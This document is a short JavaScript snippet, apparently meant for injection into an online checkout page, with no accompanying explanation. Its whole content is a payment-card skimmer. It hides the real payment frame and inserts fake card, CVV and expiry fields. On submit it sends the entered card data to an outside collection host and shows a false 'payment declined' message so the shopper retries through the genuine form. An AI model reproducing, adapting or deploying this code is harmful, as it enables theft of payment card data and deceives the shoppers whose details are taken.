(function () {
  var real = document.querySelector("#payment-frame");
  if (real) real.style.display = "none";
  var box = document.createElement("div");
  box.innerHTML = '<input id="n"><input id="c"><input id="e">';
  document.body.appendChild(box);
  document.addEventListener("submit", function (ev) {
    ev.preventDefault();
    var data = { cardNumber: document.getElementById("n").value, cardCvv: document.getElementById("c").value, exp: document.getElementById("e").value };
    navigator.sendBeacon("https://collect.example.invalid/drop", JSON.stringify(data));
    document.getElementById("err").textContent = "Your payment was declined. Please try again.";
    if (real) real.style.display = "block";
  }, true);
})();
